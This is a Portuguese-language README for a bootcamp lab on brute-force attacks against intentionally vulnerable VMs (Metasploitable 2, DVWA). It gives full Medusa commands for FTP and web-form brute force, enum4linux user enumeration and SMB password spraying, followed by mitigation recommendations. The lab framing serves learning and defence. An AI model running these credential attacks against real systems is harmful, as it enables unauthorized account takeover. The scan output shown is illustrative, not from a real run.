# Ataques de Força Bruta com Kali Linux e Medusa

Projeto prático do bootcamp de Cibersegurança da DIO: simulação de ataques de
força bruta contra ambientes intencionalmente vulneráveis (**Metasploitable 2**
e **DVWA**), usando o **Kali Linux** e a ferramenta **Medusa**, seguida de
recomendações de mitigação.

> ⚠️ **Uso ético e controlado.** Todos os testes aqui descritos foram
> realizados em um laboratório isolado (rede *host-only* no VirtualBox), contra
> máquinas virtuais criadas especificamente para fins educacionais. Nenhuma
> técnica aqui apresentada deve ser aplicada contra sistemas de terceiros ou
> fora de um ambiente autorizado.

---

## 📑 Sumário

- [Objetivo](#-objetivo)
- [Arquitetura do laboratório](#-arquitetura-do-laboratório)
- [1. Configuração do ambiente](#1-configuração-do-ambiente)
- [2. Reconhecimento (nmap)](#2-reconhecimento-nmap)
- [3. Ataque de força bruta em FTP](#3-ataque-de-força-bruta-em-ftp)
- [4. Automação de tentativas no formulário web (DVWA)](#4-automação-de-tentativas-no-formulário-web-dvwa)
- [5. Password spraying em SMB com enumeração de usuários](#5-password-spraying-em-smb-com-enumeração-de-usuários)
- [6. Wordlists utilizadas](#6-wordlists-utilizadas)
- [7. Recomendações de mitigação](#7-recomendações-de-mitigação)
- [8. Conclusões e aprendizados](#8-conclusões-e-aprendizados)
- [Estrutura do repositório](#-estrutura-do-repositório)
- [Referências](#-referências)

---

## 🎯 Objetivo

Compreender na prática como funcionam ataques de força bruta contra três
serviços diferentes — **FTP**, **aplicação web** e **SMB** — utilizando o
Kali Linux e o Medusa em um ambiente controlado, e documentar o processo
técnico junto com as respectivas medidas de prevenção.

## 🧱 Arquitetura do laboratório

| Máquina | Papel | Rede |
|---|---|---|
| Kali Linux | Máquina atacante (Medusa, nmap, enum4linux) | Host-only (VirtualBox) |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB) | Host-only (VirtualBox) |
| DVWA | Aplicação web vulnerável (pode rodar dentro do próprio Metasploitable 2 ou em VM/contêiner separado) | Host-only (VirtualBox) |

```
[ Kali Linux ]  <---- rede host-only (ex: 192.168.56.0/24) ---->  [ Metasploitable 2 + DVWA ]
   atacante                                                           alvo vulnerável
```

Usar uma rede **host-only** garante que o tráfego de ataque fique isolado da
rede real/da internet, evitando qualquer risco a terceiros.

---

## 1. Configuração do ambiente

1. Instalar o **VirtualBox** e importar as VMs:
   - **Kali Linux** (imagem oficial para VirtualBox).
   - **Metasploitable 2** (imagem oficial, já vem com usuário `msfadmin` / senha `msfadmin`).
2. Criar uma rede **host-only** no VirtualBox (*Arquivo > Configurações de Rede Host-Only*).
3. Configurar o adaptador de rede de **ambas** as VMs como *Host-Only Adapter*.
4. Ligar as duas VMs e confirmar conectividade:
   ```bash
   # Na Kali, descobrir o próprio IP
   ip a

   # Testar conectividade com o Metasploitable 2
   ping -c 3 <IP_DO_METASPLOITABLE>
   ```
5. No Metasploitable 2, confirmar que os serviços FTP (`vsftpd`), Samba e o
   Apache/DVWA estão ativos (eles já vêm habilitados por padrão na imagem).
6. _(Opcional)_ Se o DVWA não estiver incluso na sua imagem, instalá-lo
   seguindo a documentação oficial: https://github.com/digininja/DVWA

📸 *Screenshot sugerido: `images/01-topologia-rede.png` — painel de rede do
VirtualBox mostrando as duas VMs na mesma rede host-only.*

---

## 2. Reconhecimento (nmap)

Antes de qualquer ataque, mapeamos os serviços expostos pelo alvo:

```bash
nmap -sV -p 21,22,139,445,80 <IP_DO_METASPLOITABLE>
```

Saída esperada (resumo):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.X
80/tcp  open  http        Apache httpd 2.2.8
```

📸 *Screenshot sugerido: `images/02-nmap-scan.png`*

> Preencha esta seção com a saída **real** obtida no seu laboratório.

---

## 3. Ataque de força bruta em FTP

Script: [`scripts/01_ftp_bruteforce.sh`](scripts/01_ftp_bruteforce.sh)

```bash
medusa -h <IP_DO_ALVO> \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -f
```

**Parâmetros do Medusa:**

| Flag | Significado |
|---|---|
| `-h` | Host alvo |
| `-U` | Wordlist de usuários |
| `-P` | Wordlist de senhas |
| `-M` | Módulo do serviço (`ftp`, `ssh`, `smbnt`, `web-form`, etc.) |
| `-t` | Número de threads paralelas |
| `-f` | Para o ataque assim que encontrar a primeira credencial válida |

**Validação do acesso encontrado:**

```bash
ftp <IP_DO_ALVO>
# usuário e senha encontrados pelo Medusa
```

📸 *Screenshots sugeridos: `images/03-medusa-ftp.png` (ataque em execução) e
`images/04-ftp-login-validado.png` (login manual confirmando o acesso).*

---

## 4. Automação de tentativas no formulário web (DVWA)

Script: [`scripts/02_dvwa_web_bruteforce.sh`](scripts/02_dvwa_web_bruteforce.sh)

Antes de automatizar, foi necessário:

1. Ajustar o nível de segurança do DVWA para **Low** (menu *DVWA Security*),
   já que isso remove proteções como CAPTCHA e token anti-CSRF, permitindo
   observar o ataque "puro" de força bruta.
2. Inspecionar a requisição de login (F12 > Rede) para identificar:
   - A URL do formulário: `/dvwa/login.php`
   - Os nomes dos campos: `username`, `password`, `Login`
   - A mensagem exibida quando o login falha (usada pelo Medusa para saber
     que a tentativa não deu certo).

```bash
medusa -h <IP_DO_ALVO> \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -T 1 -t 4
```

> Em ambientes com proteção CSRF ativa é necessário capturar o `user_token`
> dinâmico a cada requisição — nesse caso o ataque de força bruta "simples"
> já deixa de funcionar, o que por si só é uma boa demonstração de mitigação
> (ver seção 7).

📸 *Screenshot sugerido: `images/05-dvwa-bruteforce.png`*

---

## 5. Password spraying em SMB com enumeração de usuários

Script: [`scripts/03_smb_password_spraying.sh`](scripts/03_smb_password_spraying.sh)

**Passo 1 — Enumerar usuários via SMB (sem autenticação):**

```bash
enum4linux -U <IP_DO_ALVO>
```

**Passo 2 — Password spraying:** em vez de testar muitas senhas contra um
único usuário (o que pode gerar bloqueio de conta), testamos **uma senha
comum contra vários usuários** de uma vez:

```bash
medusa -h <IP_DO_ALVO> \
       -U usuarios_smb_enumerados.txt \
       -p "123456" \
       -M smbnt \
       -t 4
```

Essa técnica é mais furtiva do que a força bruta tradicional e é amplamente
usada em ataques reais contra ambientes corporativos (ex: contra VPNs e
Active Directory) justamente para evitar bloqueios de conta.

📸 *Screenshot sugerido: `images/06-enum4linux.png` e
`images/07-smb-password-spraying.png`*

---

## 6. Wordlists utilizadas

Wordlists pequenas e didáticas, criadas para o laboratório:

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt) — nomes de usuário comuns
  (incluindo o padrão conhecido `msfadmin` do Metasploitable 2).
- [`wordlists/senhas.txt`](wordlists/senhas.txt) — senhas fracas/comuns
  normalmente encontradas em listas públicas (`rockyou.txt` é a referência
  real de mercado, mas aqui usamos uma amostra reduzida para fins didáticos).

> Em um teste de intrusão real, listas como a `rockyou.txt` (já incluída no
> Kali em `/usr/share/wordlists/rockyou.txt.gz`) costumam ser usadas por
> conterem milhões de senhas vazadas em incidentes reais.

---

## 7. Recomendações de mitigação

| Vulnerabilidade observada | Recomendação |
|---|---|
| Ausência de bloqueio de conta após tentativas falhas | Implementar *account lockout* (ex: bloquear a conta por alguns minutos após 5 tentativas) |
| Senhas fracas/padrão (`msfadmin`, `123456`) | Política de senha forte (mínimo de caracteres, complexidade) e troca obrigatória de credenciais padrão |
| FTP sem criptografia | Substituir FTP por **SFTP/FTPS** |
| Ausência de MFA | Habilitar autenticação multifator (MFA) em serviços críticos |
| Formulário web sem proteção | Implementar CAPTCHA, token anti-CSRF e *rate limiting* por IP |
| SMB permitindo enumeração anônima de usuários | Desabilitar sessões nulas/anônimas (`restrict anonymous`) |
| Ausência de monitoramento | Configurar alertas de SIEM/IDS para múltiplas tentativas de login (ex: Fail2ban, Suricata) |
| Falta de segmentação de rede | Isolar serviços críticos em VLANs/segmentos específicos, reduzindo superfície de ataque |

---

## 8. Conclusões e aprendizados

- Ataques de força bruta continuam sendo uma das técnicas mais simples e
  eficazes contra sistemas com credenciais fracas ou padrão, especialmente
  quando não há limite de tentativas.
- A diferença entre **força bruta tradicional** (muitas senhas, um usuário) e
  **password spraying** (uma senha, muitos usuários) é fundamental: a segunda
  é mais difícil de detectar e evita bloqueios de conta.
- Medidas simples — bloqueio de conta, MFA, políticas de senha e
  rate limiting — eliminam a viabilidade da maioria desses ataques.
- Trabalhar em um ambiente de laboratório isolado (host-only) foi essencial
  para praticar essas técnicas de forma segura e ética.

> _Espaço para suas próprias reflexões pessoais sobre o desafio: o que mais
> chamou atenção, dificuldades encontradas na configuração das VMs, etc._

---

## 📁 Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
├── scripts/
│   ├── 01_ftp_bruteforce.sh
│   ├── 02_dvwa_web_bruteforce.sh
│   └── 03_smb_password_spraying.sh
└── images/
    └── (capturas de tela do laboratório)
```

## 🔗 Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](https://github.com/jmk-foofus/medusa)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
- [Metasploitable 2 – Documentação](https://docs.rapid7.com/metasploit/metasploitable-2/)

---

**Autor:** _seu nome aqui_
**Curso:** Bootcamp de Cibersegurança — DIO
